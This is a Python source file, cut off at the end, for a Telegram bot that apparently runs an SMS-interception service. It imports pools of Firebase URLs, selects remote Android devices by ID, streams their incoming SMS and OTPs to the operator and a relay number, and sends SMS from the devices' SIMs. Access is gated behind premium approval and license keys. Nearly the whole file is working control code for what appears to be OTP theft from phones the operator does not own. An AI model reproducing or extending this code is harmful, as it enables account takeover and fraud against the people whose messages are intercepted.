import asyncio
import logging
import time
from datetime import datetime, timezone

from sqlalchemy.orm import Session
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import Application, CallbackQueryHandler, CommandHandler, ContextTypes, MessageHandler, filters

from app.config import get_settings
from app.user_access import approve_user, is_admin, is_allowed, list_approved_users, revoke_user
from app.database import Device, MonitorProfile, OutboundSMS, SMSMessage, SessionLocal
from app.bulk_firebase import bulk_import_from_txt
from app.channel_relay import (
    get_profile_by_channel,
    queue_manual_sms_with_firebase,
)
from app.firebase_device_admin import (
    delete_device_sms_on_panel,
    resolve_admin_device,
    restore_device_on_panel,
)
from app.firebase_sync import (
    forward_incoming_to_mynum,
    send_polling_startup_test,
    sync_profile_for_user,
    sync_profile_to_firebase,
)
from app.monitor_timer import cancel_auto_stop, schedule_auto_stop
from app.device_ui import (
    device_set_keyboard,
    format_access_approved_card,
    format_addchannel_card,
    format_device_found_card,
    format_device_not_found_card,
    format_device_set_card,
    format_firebase_connected_card,
    format_key_error_card,
    format_key_generated_card,
    format_key_set_card,
    format_monitoring_card,
    format_mynum_set_card,
    format_ping_card,
    format_premium_gate_card,
    format_inject_startup_card,
    format_send_queued,
    format_status_card,
    format_stop_card,
    STARTUP_TEST_MESSAGE,
    STARTUP_TEST_SENDER,
    format_sim_selected_card,
    format_welcome_message,
    get_selected_sim,
    get_sim_list,
    monitoring_keyboard,
    sim_monitoring_keyboard,
)
from app.license_keys import (
    generate_license_key,
    list_key_devices,
    publish_license_key,
)
from app.telegram_notify import send_inject_stream_dm
from app.services import (
    device_status,
    get_active_device,
    get_monitoring_user_ids,
    register_device,
    get_monitor_profile,
    get_or_create_monitor_profile,
    resume_monitoring,
    select_sim_slot,
    connect_firebase_url,
    set_channel_id,
    set_license_key,
    require_license_key,
    show_device_by_id,
    set_profile_phone,
    ensure_mynum_selected,
    set_user_phone,
    start_monitoring,
    stop_monitoring,
    sync_device_from_firebase,
)

logger = logging.getLogger(__name__)
settings = get_settings()
AWAITING_FIREBASE_TXT = "awaiting_firebase_txt"


def is_authorized(user_id: int | None) -> bool:
    return is_allowed(user_id)


async def reply_if_unauthorized(update: Update) -> bool:
    user_id = update.effective_user.id if update.effective_user else None
    if is_authorized(user_id):
        return True
    if update.message:
        await update.message.reply_text(
            format_premium_gate_card(user_id or 0),
            parse_mode="HTML",
        )
    return False


def format_sms(sms: SMSMessage) -> str:
    received = sms.received_at.astimezone(timezone.utc).strftime("%d %b %Y, %H:%M UTC")
    return (
        f"📱 *Device:* `{sms.device_name}`\n"
        f"📞 *From:* `{sms.sender}`\n"
        f"🕐 *Time:* {received}\n"
        f"💬 *Message:*\n{sms.message}"
    )


def format_device_line(device: Device, sms_count: int) -> str:
    status = device_status(device)
    icon = {"online": "🟢", "idle": "🟡", "offline": "🔴", "inactive": "⚫"}.get(status, "⚪")
    last_seen = (
        device.last_seen.astimezone(timezone.utc).strftime("%d %b %H:%M")
        if device.last_seen
        else "Never"
    )
    source = " 🔥" if device.firebase_key else ""
    return f"{icon} `{device.name}`{source} — {sms_count} SMS | last: {last_seen}"


async def _pin_monitoring_message(bot, chat_id: int, message_id: int) -> None:
    try:
        await bot.pin_chat_message(
            chat_id=chat_id,
            message_id=message_id,
            disable_notification=True,
        )
    except Exception as exc:
        logger.debug("Pin message failed: %s", exc)


async def _deliver_monitoring_started(
    bot,
    chat_id: int,
    profile: MonitorProfile,
    device: Device,
    ignored: int,
    *,
    message_id: int | None = None,
    reply_func=None,
    inject_total_ms: int = 15,
    startup_test_sent: bool = False,
) -> None:
    monitoring_card = format_monitoring_card(
        device,
        profile,
        ignored_sms=ignored,
        startup_test_sent=startup_test_sent,
    )
    keyboard = monitoring_keyboard(device, monitoring_active=True)

    pin_id: int | None = message_id
    try:
        if message_id is not None and reply_func:
            await reply_func(
                monitoring_card,
                parse_mode="HTML",
                reply_markup=keyboard,
            )
        elif reply_func:
            sent = await reply_func(
                monitoring_card,
                parse_mode="HTML",
                reply_markup=keyboard,
            )
            pin_id = getattr(sent, "message_id", None)
        else:
            sent = await bot.send_message(
                chat_id=chat_id,
                text=monitoring_card,
                parse_mode="HTML",
                reply_markup=keyboard,
            )
            pin_id = sent.message_id
    except Exception as exc:
        logger.error("Monitoring card edit/send failed: %s", exc)
        sent = await bot.send_message(
            chat_id=chat_id,
            text=monitoring_card,
            parse_mode="HTML",
            reply_markup=keyboard,
        )
        pin_id = sent.message_id

    if pin_id:
        await _pin_monitoring_message(bot, chat_id, pin_id)
    # Startup + CHACHA status live on the pinned monitoring card — no extra SUCCESS bubble.


async def notify_new_sms(sms: SMSMessage) -> None:
    """Bot STREAM card first, then /mynum inject in background."""
    from app.telegram_notify import send_otp_received_dm

    t0 = time.perf_counter()

    db: Session = SessionLocal()
    try:
        monitoring_users = get_monitoring_user_ids(db, sms)
        if not monitoring_users and settings.allowed_user_ids:
            monitoring_users = settings.allowed_user_ids
    finally:
        db.close()

    if not monitoring_users:
        logger.warning("No active monitors; skipping inject")
        return

    relay_targets: list[tuple[int, MonitorProfile, Device]] = []
    db = SessionLocal()
    try:
        for user_id in monitoring_users:
            profile = get_monitor_profile(db, user_id)
            device = get_active_device(db, user_id)
            if (
                profile
                and profile.is_monitoring
                and device
                and profile.phone_number
                and sms.device_id == device.id
            ):
                relay_targets.append((user_id, profile, device))
    finally:
        db.close()

    relay_ms = max(1, int((time.perf_counter() - t0) * 1000))
    for user_id, profile, device in relay_targets:
        await asyncio.gather(
            send_otp_received_dm(user_id, sms.sender, sms.message, relay_ms=relay_ms),
            forward_incoming_to_mynum(None, profile, device, sms.sender, sms.message),
            return_exceptions=True,
        )


async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user_id = update.effective_user.id if update.effective_user else None
    if not is_authorized(user_id):
        await update.message.reply_text(
            format_premium_gate_card(user_id or 0),
            parse_mode="HTML",
        )
        return

    await update.message.reply_text(format_welcome_message(), parse_mode="HTML")


async def _background_sync_device(device_id: int, telegram_user_id: int | None = None) -> None:
    """Refresh device meta from Firebase without blocking Telegram handlers."""
    from app.services import sync_device_from_firebase

    db: Session = SessionLocal()
    try:
        device = db.query(Device).filter(Device.id == device_id).first()
        if not device or not device.firebase_source_url:
            return
        await asyncio.wait_for(sync_device_from_firebase(db, device, full=True), timeout=8.0)
        if telegram_user_id:
            asyncio.create_task(sync_profile_for_user(telegram_user_id))
    except Exception:
        pass
    finally:
        db.close()


async def mynum_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    if not context.args:
        await update.message.reply_text("❌ <code>/mynum &lt;number&gt;</code>", parse_mode="HTML")
        return

    phone = context.args[0]
    db: Session = SessionLocal()
    poll_id: str | None = None
    try:
        profile = set_profile_phone(db, user.id, phone)
        device = get_active_device(db, user.id)
        if not device:
            raise ValueError("Pehle /fdy <device_id> se device select karo")
        from app.firebase_sync import publish_mynum_inject_target

        poll_id = await publish_mynum_inject_target(profile, device, telegram_user_id=user.id)
    except ValueError as exc:
        await update.message.reply_text(f"❌ {exc}")
        return
    finally:
        db.close()

    text = format_mynum_set_card(profile.phone_number or phone, poll_id=poll_id)
    if profile.sim_selected:
        await update.message.reply_text(
            text,
            parse_mode="HTML",
            reply_markup=sim_monitoring_keyboard(device),
        )
    else:
        await update.message.reply_text(text, parse_mode="HTML")


async def _prepare_monitoring(
    db: Session,
    user_id: int,
    profile: MonitorProfile,
    device: Device,
) -> None:
    from app.firebase_sync import mynum_device_id, resolve_firebase_url
    from app.license_keys import ensure_ready_for_monitoring, register_device_on_key
    from app.services import resolve_mynum_phone

    mynum = resolve_mynum_phone(profile, db)
    if mynum and not profile.phone_number:
        profile.phone_number = mynum
        profile.mynum_selected = True
        db.commit()
        db.refresh(profile)

    from app.firebase_sync import apk_config_ts

    firebase_url = resolve_firebase_url(profile, device)
    license_key = (profile.license_key or "").strip().upper()
    session_ts = apk_config_ts(profile)
    if license_key.startswith("KEY-"):
        if profile.phone_number:
            register_device_on_key(
                license_key,
                mynum_device_id(profile.phone_number),
                user_id,
            )
        await ensure_ready_for_monitoring(
            license_key,
            device.name,
            user_id,
            target_number=profile.phone_number,
            firebase_url=firebase_url,
            ts_ms=session_ts,
        )
    await sync_profile_to_firebase(profile, device)


async def _prepare_monitoring_background(user_id: int, profile_id: int, device_id: int) -> None:
    """Firebase KEY sync in fresh DB session (never reuse closed request session)."""
    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        device = db.query(Device).filter(Device.id == device_id).first()
        if not profile or not device:
            return
        await _prepare_monitoring(db, user_id, profile, device)
    except Exception as exc:
        logger.warning("Background prepare monitoring failed: %s", exc)
    finally:
        db.close()


async def _background_startup_wake(
    profile_id: int,
    device_id: int,
    *,
    skip_startup_test: bool = False,
) -> None:
    """APK wake — startup inject already inline on startmonitor when skip_startup_test."""
    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        device = db.query(Device).filter(Device.id == device_id).first()
        if not profile or not device or not profile.is_monitoring:
            return
        from app.firebase_sync import send_polling_startup_test, wake_apk_monitoring

        tasks = [wake_apk_monitoring(profile, device)]
        if not skip_startup_test:
            tasks.insert(0, send_polling_startup_test(db, profile, device, skip_config=True))

        await asyncio.wait_for(asyncio.gather(*tasks), timeout=8.0)
    except Exception as exc:
        logger.warning("Background startup/wake failed: %s", exc)
    finally:
        db.close()


async def startmonitar_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    cancel_auto_stop(user.id)
    status_msg = await update.message.reply_text(
        "⏳ <b>Monitoring start ho raha hai...</b>",
        parse_mode="HTML",
    )
    db: Session = SessionLocal()
    bot = update.get_bot()
    try:
        profile, device, ignored, inject_total_ms, startup_test_sent = await _activate_monitoring(
            db, user.id
        )
        await _deliver_monitoring_started(
            bot,
            update.effective_chat.id,
            profile,
            device,
            ignored,
            message_id=status_msg.message_id,
            reply_func=status_msg.edit_text,
            inject_total_ms=inject_total_ms or 15,
            startup_test_sent=startup_test_sent,
        )
        schedule_auto_stop(user.id, _auto_stop_minutes(profile))
    except ValueError as exc:
        hint = _monitoring_start_error_hint(str(exc))
        try:
            await status_msg.edit_text(f"❌ <b>ERROR</b>\n\n{hint}", parse_mode="HTML")
        except Exception:
            await bot.send_message(
                update.effective_chat.id,
                f"❌ <b>ERROR</b>\n\n{hint}",
                parse_mode="HTML",
            )
    except Exception as exc:
        logger.exception("Monitoring start failed for %s", user.id)
        try:
            await status_msg.edit_text(
                f"❌ <b>ERROR</b>\n\n<code>{exc}</code>",
                parse_mode="HTML",
            )
        except Exception:
            await bot.send_message(
                update.effective_chat.id,
                f"❌ ERROR: {exc}",
            )
    finally:
        db.close()


async def addchannel_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not is_authorized(user.id if user else None):
        return

    if context.args:
        channel_id = context.args[0]
    elif update.effective_chat and update.effective_chat.type in ("channel", "group", "supergroup"):
        channel_id = str(update.effective_chat.id)
    else:
        await update.message.reply_text("❌ <code>/addchannel &lt;channel-id&gt;</code>", parse_mode="HTML")
        return
    db: Session = SessionLocal()
    try:
        profile = set_channel_id(db, user.id, channel_id)
        device = get_active_device(db, user.id)
        sim_slot = 1
        if device:
            sims = get_sim_list(device)
            sim_index = profile.selected_sim_index or 0
            sim_slot = sims[sim_index]["slot"] if sims else 1
    except ValueError as exc:
        await update.message.reply_text(f"❌ {exc}")
        return
    finally:
        db.close()

    if profile and device:
        asyncio.create_task(sync_profile_for_user(user.id))
    await update.message.reply_text(
        format_addchannel_card(channel_id, sim_slot=sim_slot),
        parse_mode="HTML",
    )


def _is_inject_stream_message(text: str) -> bool:
    markers = (
        "INJECT FORWARDED!",
        "TOKEN FORWARDED!",
        "STREAM SUCCESSFUL SEND",
        STARTUP_TEST_MESSAGE,
    )
    cleaned = (text or "").strip().lower()
    if cleaned in {"pong", "ping", "hyy"}:
        return True
    return any(marker in text for marker in markers)


async def channel_sms_handler(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    message = update.channel_post or update.message
    if not message:
        return

    text = (message.text or message.caption or "").strip()
    if not text:
        return

    if _is_inject_stream_message(text):
        return

    from app.outbound_relay import is_relayable_outgoing_text, is_virtus_status_post, relay_outgoing_batch

    if is_virtus_status_post(text):
        return
    if not is_relayable_outgoing_text(text):
        logger.debug("Channel post skipped (not relayable): chat=%s text=%r", message.chat_id, text[:80])
        return

    channel_id = str(message.chat_id)
    db: Session = SessionLocal()
    try:
        linked = get_profile_by_channel(db, channel_id)
        if not linked:
            logger.warning("No profile linked to channel %s — run /addchannel", channel_id)
            return

        sent = await relay_outgoing_batch(
            db,
            linked,
            text,
            channel_message_id=message.message_id,
            source="channel",
        )
        if sent:
            logger.info("Channel relay queued %s outgoing SMS from %s", sent, channel_id)
        else:
            logger.warning("Channel relay matched %s profiles but sent 0 from %s", len(linked), channel_id)
    finally:
        db.close()


async def _sim_menu_after_stop(
    db: Session,
    user_id: int,
    device: Device | None,
    profile: MonitorProfile | None,
) -> tuple[str, InlineKeyboardMarkup | None]:
    if not device:
        return format_stop_card(), None
    sim_index = (profile.selected_sim_index or 0) if profile else 0
    if device.firebase_source_url:
        asyncio.create_task(_background_sync_device(device.id, user_id))
    return (
        format_device_set_card(device, sim_index, profile),
        device_set_keyboard(device),
    )


async def stopmonitar_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not is_authorized(user.id if user else None):
        return

    db: Session = SessionLocal()
    profile = None
    device = None
    try:
        profile = stop_monitoring(db, user.id)
        device = get_active_device(db, user.id)
        cancel_auto_stop(user.id)
        if profile:
            asyncio.create_task(sync_profile_for_user(user.id))
        text, keyboard = await _sim_menu_after_stop(db, user.id, device, profile)
    except ValueError as exc:
        await update.message.reply_text(f"❌ {exc}")
        return
    finally:
        db.close()

    await update.message.reply_text(text, parse_mode="HTML", reply_markup=keyboard)


async def allfirebase_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not is_authorized(user.id if user else None):
        return

    context.user_data[AWAITING_FIREBASE_TXT] = True
    await update.message.reply_text("📄 .txt file attach karo", parse_mode="HTML")


async def firebase_txt_upload_handler(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user or not context.user_data.get(AWAITING_FIREBASE_TXT):
        return
    if not is_authorized(user.id):
        return

    document = update.message.document
    if not document:
        return

    filename = (document.file_name or "").lower()
    if not filename.endswith(".txt"):
        await update.message.reply_text("❌ Sirf `.txt` file bhejo.")
        return

    context.user_data[AWAITING_FIREBASE_TXT] = False
    status_msg = await update.message.reply_text("⏳ Txt file read ho rahi hai — Firebase scan start...")

    try:
        telegram_file = await document.get_file()
        raw = await telegram_file.download_as_bytearray()
        content = raw.decode("utf-8", errors="ignore")
    except Exception as exc:
        await status_msg.edit_text(f"❌ File read error: {exc}")
        return

    db: Session = SessionLocal()

    async def on_progress(done: int, total: int, imported: int) -> None:
        try:
            await status_msg.edit_text(
                f"⏳ Import ho raha hai...\n"
                f"Lines: {done}/{total}\n"
                f"Devices: {imported}"
            )
        except Exception:
            pass

    try:
        result = await bulk_import_from_txt(db, content, live_fetch=True, on_progress=on_progress)
    except ValueError as exc:
        await status_msg.edit_text(f"❌ {exc}")
        return
    except Exception as exc:
        logger.error("Bulk firebase import failed: %s", exc)
        await status_msg.edit_text(f"❌ Import failed: {exc}")
        return
    finally:
        db.close()

    pool_total = result.get("pool_urls", result["pool_total"])
    await status_msg.edit_text(
        "✅ <b>SCAN DONE</b>\n\n"
        "<pre>"
        f"URLs found: {result['lines']}\n"
        f"New added: {result['imported']}\n"
        f"Total pool: {pool_total}\n"
        f"Failed: {result['failed']}"
        "</pre>",
        parse_mode="HTML",
    )


async def setfirebase_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not is_authorized(user.id if user else None):
        return

    if not context.args:
        await update.message.reply_text("❌ <code>/setfirebase &lt;url&gt;</code>", parse_mode="HTML")
        return

    firebase_url = " ".join(context.args)
    status_msg = await update.message.reply_text("⏳ Firebase connect ho raha hai...")

    db: Session = SessionLocal()
    device = None
    try:
        profile, total, online_count, device_ids = await connect_firebase_url(db, user.id, firebase_url)
        if profile.active_device_id:
            device = db.query(Device).filter(Device.id == profile.active_device_id).first()
    except ValueError as exc:
        await status_msg.edit_text(f"❌ {exc}")
        return
    except Exception as exc:
        logger.error("Firebase connect failed: %s", exc)
        await status_msg.edit_text(f"❌ Firebase error: {exc}")
        return
    finally:
        db.close()

    asyncio.create_task(sync_profile_for_user(user.id))
    await status_msg.edit_text(
        format_firebase_connected_card(
            profile.firebase_url or firebase_url,
            online_count,
            total,
            device_ids=device_ids,
        ),
        parse_mode="HTML",
    )


def _normalize_device_id_args(args: list[str]) -> str:
    cleaned = [part.strip() for part in args if part and part.strip()]
    if cleaned and cleaned[0].lower() in {"/a", "/fdy", "/fy", "/fb", "/la", "a", "fdy", "fy", "fb"}:
        cleaned = cleaned[1:]
    return cleaned[0] if cleaned else ""


async def device_select_command(
    update: Update,
    context: ContextTypes.DEFAULT_TYPE,
    *,
    bind_license_key: bool = False,
    require_key: bool = False,
) -> None:
    """Find device — /fdy without key; /a with license key for inject."""
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    if require_key:
        db: Session = SessionLocal()
        try:
            profile = get_monitor_profile(db, user.id)
            require_license_key(profile)
        except ValueError as exc:
            await update.message.reply_text(f"❌ {exc}", parse_mode="HTML")
            return
        finally:
            db.close()

    if not context.args:
        cmd = (update.message.text or "").split()[0]
        await update.message.reply_text(f"❌ <code>{cmd} &lt;device_id&gt;</code>", parse_mode="HTML")
        return

    deviceid = _normalize_device_id_args(list(context.args))
    if not deviceid:
        await update.message.reply_text("❌ <code>/fdy &lt;device_id&gt;</code>", parse_mode="HTML")
        return

    import time

    status_msg = await update.message.reply_text(
        f"🔍 Device <code>{deviceid}</code> dhundh raha hoon...",
        parse_mode="HTML",
    )
    db: Session = SessionLocal()
    t0 = time.perf_counter()
    was_monitoring = False
    old_device_id = None
    try:
        existing = get_monitor_profile(db, user.id)
        if existing:
            was_monitoring = bool(existing.is_monitoring)
            old_device_id = existing.active_device_id
        device, profile = await asyncio.wait_for(
            show_device_by_id(
                db,
                deviceid,
                user.id,
                bind_license_key=bind_license_key,
            ),
            timeout=90.0,
        )
        found_ms = max(1, int((time.perf_counter() - t0) * 1000))
        monitoring_stopped = was_monitoring and (
            old_device_id != device.id or not profile.is_monitoring
        )
    except asyncio.TimeoutError:
        from app.services import get_all_firebase_urls

        db_count = len(get_all_firebase_urls(db))
        await status_msg.edit_text(
            format_device_not_found_card(deviceid, db_count),
            parse_mode="HTML",
        )
        return
    except LookupError as exc:
        message = str(exc)
        if message.startswith("multiple:"):
            options = message.removeprefix("multiple:").split("|")
            lines = [f"🔎 <b>{len(options)}+ matches</b> for <code>{deviceid}</code>\n"]
            for option in options:
                name, _fb = (option.split(":", 1) + ["-"])[:2]
                lines.append(f"• <code>{name}</code>")
            await status_msg.edit_text("\n".join(lines), parse_mode="HTML")
            return
        if message.startswith("notfound:"):
            db_count = int(message.removeprefix("notfound:") or "0")
            await status_msg.edit_text(
                format_device_not_found_card(deviceid, db_count),
                parse_mode="HTML",
            )
            return
        total = db.query(Device).count()
        await status_msg.edit_text(
            f"❌ Device <code>{deviceid}</code> nahi mili (pool: {total})",
            parse_mode="HTML",
        )
        return
    except Exception as exc:
        logger.error("Device lookup failed: %s", exc)
        await status_msg.edit_text(f"❌ Error: {exc}")
        return
    finally:
        db.close()

    try:
        await status_msg.delete()
    except Exception:
        pass
    try:
        await send_device_set_ui(
            update.message,
            device,
            profile,
            card="found" if bind_license_key is False else "set",
            found_ms=found_ms if bind_license_key is False else None,
            monitoring_was_stopped=monitoring_stopped if bind_license_key is False else False,
        )
    except Exception as exc:
        logger.error("Device card send failed: %s", exc)
        await update.message.reply_text(
            f"✅ Device <code>{device.name}</code> found\n"
            "❌ Card send error — dubara try karo",
            parse_mode="HTML",
        )


async def fdy_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await device_select_command(update, context, bind_license_key=False)


async def setdevice_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    if not context.args:
        db: Session = SessionLocal()
        try:
            active = get_active_device(db, user.id)
            profile = get_monitor_profile(db, user.id)
            if active:
                await send_device_set_ui(update.message, active, profile)
                return
        finally:
            db.close()

    await device_select_command(update, context, bind_license_key=False)


async def fy_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Legacy alias — use /a (KEY required for inject device)."""
    await a_command(update, context)


async def send_device_set_ui(
    message,
    device: Device,
    profile: MonitorProfile | None = None,
    *,
    card: str = "set",
    found_ms: int | None = None,
    monitoring_was_stopped: bool = False,
) -> None:
    sim_index = profile.selected_sim_index if profile else 0
    if card == "found":
        text = format_device_found_card(
            device,
            profile,
            found_ms=found_ms,
            monitoring_was_stopped=monitoring_was_stopped,
        )
        keyboard = device_set_keyboard(device, compact=True)
    else:
        text = format_device_set_card(
            device,
            selected_sim=sim_index,
            profile=profile,
            status=device_status(device),
        )
        keyboard = device_set_keyboard(device)
    await message.reply_text(text, parse_mode="HTML", reply_markup=keyboard)

    if device.firebase_source_url:
        uid = profile.telegram_user_id if profile else None
        asyncio.create_task(_background_sync_device(device.id, uid))


async def a_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    if not context.args:
        db: Session = SessionLocal()
        try:
            active = get_active_device(db, user.id)
            profile = get_monitor_profile(db, user.id)
            if active:
                await send_device_set_ui(update.message, active, profile)
                return
        finally:
            db.close()
        await update.message.reply_text("❌ <code>/a &lt;device_id&gt;</code>", parse_mode="HTML")
        return

    await device_select_command(
        update,
        context,
        bind_license_key=True,
        require_key=True,
    )


async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await stopmonitar_command(update, context)


async def resume_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    cancel_auto_stop(user.id)
    db: Session = SessionLocal()
    inject_total_ms = 15
    ignored = 0
    try:
        profile = get_monitor_profile(db, user.id)
        device = get_active_device(db, user.id)
        if not profile or not device:
            raise ValueError("Pehle device select karo")
        profile, device = resume_monitoring(db, user.id)
        from app.firebase_sms_sync import mark_monitoring_baseline_started
        from app.firebase_sync import send_recharge_check_sms, wake_apk_monitoring

        mark_monitoring_baseline_started(device, profile, db)
        ignored = 0
        asyncio.create_task(_background_monitoring_baseline(profile.id, device.id))
        asyncio.create_task(_prepare_monitoring_background(user.id, profile.id, device.id))
        startup_test_sent = False
        try:
            startup_result, _, _ = await asyncio.wait_for(
                asyncio.gather(
                    send_polling_startup_test(db, profile, device, skip_config=True),
                    send_recharge_check_sms(db, profile, device),
                    wake_apk_monitoring(profile, device),
                ),
                timeout=1.2,
            )
            sent, inject_total_ms = startup_result
            startup_test_sent = bool(sent)
        except Exception:
            inject_total_ms = 15
    except ValueError as exc:
        await update.message.reply_text(f"❌ {_monitoring_start_error_hint(str(exc))}")
        return
    finally:
        db.close()

    await _deliver_monitoring_started(
        update.get_bot(),
        update.effective_chat.id,
        profile,
        device,
        int(ignored),
        reply_func=update.message.reply_text,
        inject_total_ms=inject_total_ms or 15,
        startup_test_sent=startup_test_sent,
    )
    schedule_auto_stop(user.id, _auto_stop_minutes(profile))


async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not is_authorized(user.id if user else None):
        return

    db: Session = SessionLocal()
    try:
        profile = get_monitor_profile(db, user.id)
        device = get_active_device(db, user.id)
        if device and device.firebase_source_url:
            try:
                device = await asyncio.wait_for(
                    sync_device_from_firebase(db, device, full=False),
                    timeout=4.0,
                )
            except Exception:
                pass
    finally:
        db.close()

    await update.message.reply_text(
        format_status_card(device, profile),
        parse_mode="HTML",
    )


async def send_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not is_authorized(user.id if user else None):
        return

    if len(context.args) < 2:
        await update.message.reply_text("❌ <code>/send &lt;number&gt; &lt;message&gt;</code>", parse_mode="HTML")
        return

    to_number = context.args[0]
    message = " ".join(context.args[1:])
    db: Session = SessionLocal()
    try:
        profile = get_monitor_profile(db, user.id)
        device = get_active_device(db, user.id)
        if not profile or not device:
            await update.message.reply_text("❌ Pehle /setdevice <id> se device select karo.")
            return
        outbound = await queue_manual_sms_with_firebase(db, profile, device, to_number, message)
        sims = get_sim_list(device)
        sim_slot = sims[profile.selected_sim_index or 0]["slot"] if sims else outbound.sim_slot
    except Exception as exc:
        await update.message.reply_text(f"❌ {exc}")
        return
    finally:
        db.close()

    await update.message.reply_text(
        format_send_queued(to_number, message, sim_slot),
        parse_mode="HTML",
    )


async def approve_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user or not is_admin(user.id):
        await update.message.reply_text("❌ Sirf admin is command use kar sakta hai.")
        return

    if not context.args:
        await update.message.reply_text("❌ <code>/approve &lt;telegram_id&gt;</code>", parse_mode="HTML")
        return

    try:
        target_id = int(context.args[0].strip())
    except ValueError:
        await update.message.reply_text("❌ Valid numeric Telegram user ID daalo.")
        return

    username = context.args[1].lstrip("@") if len(context.args) > 1 else None
    ok, message = approve_user(user.id, target_id, username=username)
    if ok:
        await update.message.reply_text(
            f"✅ <b>{message}</b> — <code>{target_id}</code>",
            parse_mode="HTML",
        )
        try:
            await update.get_bot().send_message(
                chat_id=target_id,
                text=format_access_approved_card(),
                parse_mode="HTML",
            )
        except Exception as exc:
            logger.debug("Could not notify approved user %s: %s", target_id, exc)
    else:
        await update.message.reply_text(f"❌ {message}")


async def revoke_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user or not is_admin(user.id):
        await update.message.reply_text("❌ Sirf admin is command use kar sakta hai.")
        return

    if not context.args:
        await update.message.reply_text("❌ <code>/revoke &lt;telegram_id&gt;</code>", parse_mode="HTML")
        return

    try:
        target_id = int(context.args[0].strip())
    except ValueError:
        await update.message.reply_text("❌ Valid numeric Telegram user ID daalo.")
        return

    ok, message = revoke_user(user.id, target_id)
    await update.message.reply_text(f"{'✅' if ok else '❌'} {message}")


async def users_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user or not is_admin(user.id):
        await update.message.reply_text("❌ Sirf admin is command use kar sakta hai.")
        return

    lines = ["👥 <b>Approved Users</b>\n"]
    for admin_id in sorted(settings.allowed_user_ids):
        lines.append(f"🛡 Admin: <code>{admin_id}</code> (.env)")

    approved = list_approved_users()
    if approved:
        for row in approved:
            name = f"@{row.username}" if row.username else "no-username"
            lines.append(f"✅ <code>{row.telegram_user_id}</code> — {name}")
    else:
        lines.append("\nKoi bot-approved user nahi.")

    lines.append("\nAdd: <code>/approve &lt;id&gt;</code>")
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def injecttest_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Manual startup inject test — same as monitoring ON test SMS."""
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    db: Session = SessionLocal()
    try:
        profile = get_monitor_profile(db, user.id)
        device = get_active_device(db, user.id)
        if not profile or not device:
            raise ValueError("Pehle device + /mynum set karo")
        if not profile.phone_number:
            raise ValueError("Pehle /mynum <apk-phone> set karo")
        cancel_auto_stop(user.id)
        profile.is_monitoring = True
        profile.started_at = datetime.now(timezone.utc)
        db.commit()
        db.refresh(profile)
        await _prepare_monitoring(db, user.id, profile, device)
        sent, ms = await send_polling_startup_test(db, profile, device, skip_config=True)
        from app.firebase_sync import wake_apk_monitoring

        await wake_apk_monitoring(profile, device)
    except ValueError as exc:
        await update.message.reply_text(f"❌ {exc}", parse_mode="HTML")
        return
    finally:
        db.close()

    if sent:
        from app.firebase_sync import mynum_device_id, resolve_apk_firebase_url

        poll_id = mynum_device_id(profile.phone_number or "")
        await update.message.reply_text(
            format_inject_startup_card(
                STARTUP_TEST_SENDER,
                STARTUP_TEST_MESSAGE,
                total_ms=ms,
                poll_id=poll_id,
                firebase_url=resolve_apk_firebase_url(profile, device),
            ),
            parse_mode="HTML",
        )
        schedule_auto_stop(user.id, _auto_stop_minutes(profile))
    else:
        await update.message.reply_text(
            "❌ Inject queue push failed — check /mynum, KEY, device Firebase URL\n"
            "APK phone: START SERVICE ON + same KEY + rooted",
            parse_mode="HTML",
        )


def _auto_stop_minutes(profile: MonitorProfile) -> int:
    if profile.auto_stop_minutes is None:
        return 15
    return profile.auto_stop_minutes


async def autostop_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Set monitoring auto-stop timer (/autostop 60 or /autostop 0 to disable)."""
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    db: Session = SessionLocal()
    try:
        profile = get_or_create_monitor_profile(db, user.id)
        if not context.args:
            minutes = _auto_stop_minutes(profile)
            status = "OFF (manual /stop tak)" if minutes <= 0 else f"{minutes} minutes"
            await update.message.reply_text(
                f"⏱️ <b>Auto-stop:</b> {status}\n\n"
                "<code>/autostop 60</code> — 60 min baad band\n"
                "<code>/autostop 0</code> — auto-stop band (jab tak /stop na karo)",
                parse_mode="HTML",
            )
            return

        raw = context.args[0].strip().lower()
        if raw in {"off", "0", "disable", "none", "no"}:
            minutes = 0
        else:
            try:
